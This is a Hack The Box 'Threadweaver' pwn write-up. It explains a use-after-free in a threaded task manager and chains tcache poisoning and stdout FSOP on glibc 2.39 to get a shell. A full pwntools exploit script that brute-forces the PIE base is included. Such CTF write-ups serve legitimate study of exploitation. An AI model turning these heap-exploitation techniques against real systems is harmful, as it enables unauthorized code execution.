---
type: challenge
platform: Hack The Box
category: "pwn"
difficulty: "hard"
status: Documents
date_started: 2026-06-21
date_completed: 2026-06-21
tags:
  - htb
  - challenge
---

# Threadweaver

## Overview

> [!note] Challenge Scenario
>
> > A task management service with a worker thread and a plugin system.
>
> 64-bit PIE ELF binary (Full RELRO, NX, Canary, FORTIFY, SHSTK, IBT) with glibc 2.39 (Ubuntu). The binary manages fixed-size tasks (`malloc(0x100)`) in the main thread and processes queued tasks asynchronously in a worker thread through a plugin callback (`libplugin.so`). The goal is to exploit a use-after-free vulnerability to gain remote code execution despite all modern mitigations being enabled.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in the available material.

## Vulnerability

### Binary Protections

All modern mitigations are active:

- **Full RELRO** — GOT is read-only, no GOT overwrite
- **Stack Canary** — no stack smashing
- **NX** — no shellcode on stack/heap
- **PIE** — randomized base address
- **FORTIFY** — hardened libc calls
- **SHSTK/IBT** — Intel CET shadow stack and indirect branch tracking
- **glibc 2.39** — no `__free_hook`/`__malloc_hook`, safe-linking enabled
- **`_exit()`** — skips `_IO_flush_all_lockp`, so `_IO_list_all` FSOP via exit won't work

### Task Structure (PIE+0x4140, 5 entries, stride 0x18)

```
+0x00 void*  ptr        // malloc(0x100)
+0x08 size_t size       // always 0x100
+0x10 int    refcount   // atomic
+0x14 int    used       // 1 = slot in use; set on create, NEVER cleared
```

### BSS Layout

| Address    | Purpose                                                          |
| ---------- | ---------------------------------------------------------------- |
| PIE+0x4020 | Writable `stdout` copy relocation (pointer to `_IO_2_1_stdout_`) |
| PIE+0x4030 | Writable `stdin` copy relocation                                 |
| PIE+0x4040 | Writable `stderr` copy relocation                                |
| PIE+0x4110 | `plugin_read` function pointer (dlsym'd)                         |
| PIE+0x4118 | `plugin_process` function pointer (dlsym'd)                      |
| PIE+0x4140 | `tasks[5]` array                                                 |

### Menu Operations

1. **Create** — finds slot with `used==0`, size must be 0x100, `malloc(0x100)`, memset zero, refcount=1, used=1
2. **Edit** — idx<=4, used!=0, read up to `size` bytes into `ptr` (clamped, no overflow)
3. **View** — idx<=4, used!=0, write `size` bytes from `ptr`
4. **Delete** — idx<=4, used!=0, refcount>0; atomic refcount--; if old==1 → `free(ptr)`. **Does NOT null ptr, does NOT clear used**
5. **Process** — refcount++, queue cmd=1 to worker; worker calls `plugin_process(ptr, size)`, then refcount-- and `free(ptr)` if refcount hits 0
6. **Read plugin state** — worker copies TLS buffer to static buffer, hexdumps 32 bytes
7. **Task status** — prints alive tasks' size+refcount
8. **Exit** — `_exit()` (skips atexit/flush)

### Vulnerability: Stale Task UAF

Delete frees `ptr` but **never clears** `used`, `ptr`, or `size`. The slot remains "valid" for View, Edit, and Process operations:

- **UAF read** via View on freed chunk → leak heap metadata
- **UAF write** via Edit on freed chunk → poison tcache fd
- **Cross-thread free** via Process on stale slot → worker frees the same chunk from worker thread's tcache

The cross-thread behavior is the critical insight: **tcache is per-thread** in glibc 2.39. Worker frees go to the worker's tcache, not the main thread's. This allows filling the worker tcache (7 entries for size 0x110) and forcing the 8th free into the **unsorted bin** for a libc leak.

### Key Constraint: Only 5 Creates Ever

Since `used` is never cleared, each slot can only be Created once. The entire exploit must work within exactly 5 Create operations.

## Exploitation

### Stage 1: Heap/Tcache Metadata Leak

Create slot 0 (chunk A), then Delete slot 0. View slot 0 reads freed tcache metadata:

- `heap_mask = chunk_addr >> 12` (safe-linking key)
- `tcache_key` (double-free detection)

```python
# Create slot 0, delete it, view freed metadata
io.send(op_create() + op_delete(0) + op_view(0))
io.recvuntil(b"bytes:\n")
data = io.recvn(0x100)
heap_mask = u64(data[:8])
tcache_key = u64(data[8:16])
```

### Stage 2: Worker-Thread Unsorted Bin Libc Leak

Create slots 1 and 2 (chunks A-reuse and B as guard). Stale slot 0 still points to A.

Repeatedly `Process(0)` — each time the worker frees A into the **worker's** tcache. Before each Process, Edit slot 1 to clear the tcache key (bypasses double-free detection). After 7 worker frees (fills worker tcache bin for 0x110), free A and B from main thread, then Process(0) one more time — the 8th worker free overflows into the **unsorted bin**.

```python
# Fill worker tcache with 7 frees of chunk A
for _ in range(7):
    io.send(op_edit(1, b"\0" * 0x20) + op_process(0))
    time.sleep(WORKER_SLEEP)


# Free A and B from main thread, then 8th worker free → unsorted bin
io.send(op_edit(1, b"\0" * 0x20) + op_delete(1) + op_delete(2))
io.send(op_edit(1, b"\0" * 0x20) + op_process(0))

# Read unsorted bin fd → libc base
io.send(op_view(1) + op_view(2))
arena_fd = u64(io.recvn(8))
libc_base = arena_fd - 0x203B20
```

View slot 2 reads B's protected tcache fd, which allows recovering exact chunk A and B addresses via safe-linking math.

### Stage 3: Tcache Poison into Task Table

Stale slot 2 still points to freed chunk B (main tcache head). Edit slot 2 to poison B's tcache fd with a safe-linked pointer to `PIE+TASKS-0xA0`:

```python
target = pie_base + TASKS - 0xA0
poison = p64(protect(chunk_b >> 12, target)) + p64(0)
io.send(op_edit(2, poison) + op_create() + op_create())
```

Two Creates: first pops B (slot 3), second pops `PIE+TASKS-0xA0` (slot 4). The target is offset by `-0xA0` so Create's memset zero doesn't clobber slot 4's own entry.

Edit slot 4 overwrites the task table:

- slot 0 → chunk A (for fake FILE struct)
- slot 1 → chunk B (for fake wide data/vtable)
- slot 2 → PIE+0x4020 (binary's writable `stdout` copy pointer)

Verification: Task Status (opt 7) confirms custom refcount values (0x1337) appear.

### Stage 4: Stdout FSOP via `_IO_wfile_jumps`

**Key insight:** Overwrite the `stdout` **POINTER** in BSS (PIE+0x4020), not the `_IO_2_1_stdout_` struct itself. This avoids the chicken-and-egg problem where Create zeros 0x100 bytes at the target, breaking puts/printf before Edit can rebuild it.

Build fake FILE in chunk A:

```python
fp = bytearray(0x100)
fp[:8] = b" sh\0\0\0\0\0"          # _flags → command for system()
# _IO_buf_base/_IO_buf_end → writable buffer in chunk A
# _lock → writable zero area in chunk A
# _wide_data → chunk B
# vtable → libc + _IO_wfile_jumps (passes vtable validation)
```

Build fake wide data + fake wide vtable in chunk B:

```python
wide = bytearray(0x100)
# _wide_vtable → B + 0x60
# *(B + 0x60 + 0x68) → libc + system  (the __doallocate slot)
```

Final writes via retargeted task table:

```python
io.send(
    op_edit(0, fake_file) +          # write fake FILE to chunk A
    op_edit(1, fake_wide) +          # write fake wide data to chunk B
    op_edit(2, p64(chunk_a))         # overwrite stdout pointer → chunk A
)
```

**Trigger:** Next `printf`/`puts` in menu loop → stdout → fake FILE → `_IO_wfile_xsputn` → `_IO_wfile_overflow` → `_IO_wdoallocbuf` → `wide_vtable->__doallocate(fp)` → `system(" sh")` → **shell!**

### Stage 5: PIE Delta Brute Force

PIE base is not leaked directly. With the bundled loader, PIE mapping is at `libc_base + delta` where delta is page-aligned. Brute-force delta in range 0x210000..0x430000 (then fallback 0x1000..0x1000000). 8 parallel workers, each attempt is independent (wrong delta crashes harmlessly). Typically finds correct delta within seconds (~7 attempts in testing).

### Full Solve Script

```python
#!/usr/bin/env python3
from __future__ import annotations

import argparse
import base64
import binascii
import os
import sys
import time
from concurrent.futures import FIRST_COMPLETED, ThreadPoolExecutor, wait
from dataclasses import dataclass


from pwn import ELF, context, p32, p64, remote, u64
from pwnlib.exception import PwnlibException

ROOT = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.join(ROOT, "threadweaver")
LIBC_PATH = os.path.join(ROOT, "libc.so.6")

elf = ELF(BIN, checksec=False)
libc = ELF(LIBC_PATH, checksec=False)
context.binary = elf
context.log_level = "critical"

TASKS = 0x4140
STDOUT_COPY = 0x4020
MAIN_ARENA_UNSORTED = 0x203B20
IO_WFILE_JUMPS = 0x202228
SYSTEM = libc.symbols["system"]
VERIFY_REFCOUNT = 0x1337
VERIFY_MARKER = f"refcount={VERIFY_REFCOUNT}".encode()


JOBS = 8
WORKER_SLEEP = 0.30
TIMEOUT = 8.0
SHELL_WAIT = 3.0

PRIMARY_DELTA_START = 0x210000
PRIMARY_DELTA_END = 0x430000
FULL_DELTA_START = 0x1000
FULL_DELTA_END = 0x1000000


class ExploitError(RuntimeError):
    pass


@dataclass(frozen=True)
class Leaks:
    heap_mask: int
    tcache_key: int
    chunk_a: int
    chunk_b: int
    libc_base: int


def protect(mask: int, ptr: int) -> int:
    return mask ^ ptr


def task_entry(ptr: int, size: int = 0x100, refcount: int = 1, used: int = 1) -> bytes:
    return p64(ptr) + p64(size) + p32(refcount) + p32(used)



def op_create() -> bytes:
    return b"1\n256\n"

def op_edit(idx: int, data: bytes) -> bytes:
    return b"2\n" + str(idx).encode() + b"\n" + str(len(data)).encode() + b"\n" + data

def op_delete(idx: int) -> bytes:
    return b"4\n" + str(idx).encode() + b"\n"

def op_process(idx: int) -> bytes:
    return b"5\n" + str(idx).encode() + b"\n"

def op_view(idx: int) -> bytes:
    return b"3\n" + str(idx).encode() + b"\n"

def op_status() -> bytes:
    return b"7\n"


def connect(host: str, port: int):
    io = remote(host, port, level="critical")
    io.settimeout(TIMEOUT)
    return io



def leak_tcache(io) -> tuple[int, int]:
    io.recvuntil(b"> ")
    io.send(op_create() + op_delete(0) + op_view(0))
    io.recvuntil(b"bytes:\n")
    data = io.recvn(0x100)
    heap_mask = u64(data[:8])
    tcache_key = u64(data[8:16])
    return heap_mask, tcache_key


def recover_chunk_pair(heap_mask: int, protected_b_fd: int) -> tuple[int, int]:
    page = heap_mask << 12
    for low in range(0, 0x1000, 0x10):
        chunk_a = page + low
        chunk_b = chunk_a + 0x110
        if protect(chunk_b >> 12, chunk_a) == protected_b_fd:
            return chunk_a, chunk_b
    raise ExploitError("could not recover heap chunk low bits")



def leak_unsorted(io, heap_mask: int) -> tuple[int, int, int]:
    zero = b"\0" * 0x20
    io.send(op_create() + op_create())
    time.sleep(max(0.1, WORKER_SLEEP * 2))

    for _ in range(7):
        io.send(op_edit(1, zero) + op_process(0))
        time.sleep(WORKER_SLEEP)

    io.send(op_edit(1, zero) + op_delete(1) + op_delete(2))
    io.send(op_edit(1, zero) + op_process(0))
    time.sleep(max(0.1, WORKER_SLEEP * 2))

    io.send(op_view(1) + op_view(2))
    io.recvuntil(b"[Task 1] 256 bytes:\n")
    arena_fd = u64(io.recvn(8))
    io.recvuntil(b"[Task 2] 256 bytes:\n")
    protected_b_fd = u64(io.recvn(8))
    chunk_a, chunk_b = recover_chunk_pair(heap_mask, protected_b_fd)
    return arena_fd, chunk_a, chunk_b



def collect_leaks(io) -> Leaks:
    heap_mask, tcache_key = leak_tcache(io)
    arena_fd, chunk_a, chunk_b = leak_unsorted(io, heap_mask)
    libc_base = arena_fd - MAIN_ARENA_UNSORTED
    return Leaks(heap_mask, tcache_key, chunk_a, chunk_b, libc_base)


def build_fsop(leaks: Leaks) -> tuple[bytes, bytes]:
    fake_wide_vtable = leaks.chunk_b + 0x60
    lock = leaks.chunk_a + 0xF0
    buf = leaks.chunk_a + 0xF8

    fp = bytearray(0x100)
    fp[:8] = b" sh\0\0\0\0\0"  # _flags → " sh" for system()


    def qword(offset, value):
        fp[offset:offset + 8] = p64(value)

    qword(0x20, 0)                              # _IO_write_base
    qword(0x28, 0)                              # _IO_write_ptr
    qword(0x38, buf)                            # _IO_buf_base
    qword(0x40, buf + 0x100)                    # _IO_buf_end
    qword(0x88, lock)                           # _lock
    qword(0x90, 0xFFFFFFFFFFFFFFFF)             # _offset
    qword(0xA0, leaks.chunk_b)                  # _wide_data
    fp[0xC0:0xC4] = p32(0)                      # _mode
    qword(0xD8, leaks.libc_base + IO_WFILE_JUMPS)  # vtable


    wide = bytearray(0x100)

    def wide_qword(offset, value):
        wide[offset:offset + 8] = p64(value)

    wide_qword(0xE0, fake_wide_vtable)                  # _wide_vtable
    wide_qword(0x60 + 0x68, leaks.libc_base + SYSTEM)   # __doallocate slot

    return bytes(fp), bytes(wide)


def build_final_payloads(leaks: Leaks, pie_base: int) -> tuple[bytes, bytes, bytes]:
    target = pie_base + TASKS - 0xA0
    poison = (p64(protect(leaks.chunk_b >> 12, target)) + p64(0)).ljust(0x20, b"\0")

    table = b"\0" * 0xA0
    table += task_entry(leaks.chunk_a, refcount=VERIFY_REFCOUNT)
    table += task_entry(leaks.chunk_b, refcount=VERIFY_REFCOUNT)
    table += task_entry(pie_base + STDOUT_COPY, refcount=VERIFY_REFCOUNT)
    table += task_entry(0, 0, 0, 0)


    fake_file, fake_wide = build_fsop(leaks)
    return poison, table, (
        op_edit(0, fake_file) +
        op_edit(1, fake_wide) +
        op_edit(2, p64(leaks.chunk_a))
    )


def attempt(host: str, port: int, delta: int) -> bytes:
    io = connect(host, port)
    try:
        leaks = collect_leaks(io)
        pie_base = leaks.libc_base + delta

        poison, table, fsop_writes = build_final_payloads(leaks, pie_base)
        io.send(op_edit(2, poison) + op_create() + op_create())
        time.sleep(max(0.15, WORKER_SLEEP * 3))
        io.send(op_edit(4, table) + op_status())
        status = io.recvuntil(b"[*] Task summary:")
        status += io.recvuntil(b"8. Exit\n")
        assert VERIFY_MARKER in status, "task table verification failed"


        io.send(fsop_writes)
        time.sleep(0.2)
        io.sendline(b"echo TW_SHELL; id; cat /flag*; exit")
        return io.recvrepeat(SHELL_WAIT)
    finally:
        io.close()


def run(host: str, port: int) -> int:
    deltas = list(range(PRIMARY_DELTA_START, PRIMARY_DELTA_END + 1, 0x1000))
    primary_set = set(deltas)
    deltas += [d for d in range(FULL_DELTA_START, FULL_DELTA_END + 1, 0x1000)
               if d not in primary_set]

    executor = ThreadPoolExecutor(max_workers=min(JOBS, len(deltas)))
    pending = {}
    next_idx = 0


    def submit():
        nonlocal next_idx
        if next_idx < len(deltas):
            f = executor.submit(attempt, host, port, deltas[next_idx])
            pending[f] = deltas[next_idx]
            next_idx += 1

    for _ in range(min(JOBS, len(deltas))):
        submit()

    while pending:
        done, _ = wait(pending, return_when=FIRST_COMPLETED)
        for future in done:
            delta = pending.pop(future)
            try:
                output = future.result()
            except Exception:
                submit()
                continue
            if b"TW_SHELL" in output:
                print(output.decode("latin1", errors="replace"))
                executor.shutdown(wait=False, cancel_futures=True)
                return 0
            submit()


    executor.shutdown(wait=False, cancel_futures=True)
    return 1


if __name__ == "__main__":
    import argparse
    p = argparse.ArgumentParser()
    p.add_argument("host")
    p.add_argument("port", type=int)
    args = p.parse_args()
    raise SystemExit(run(args.host, args.port))
```

## Flag

`HTB{...}`
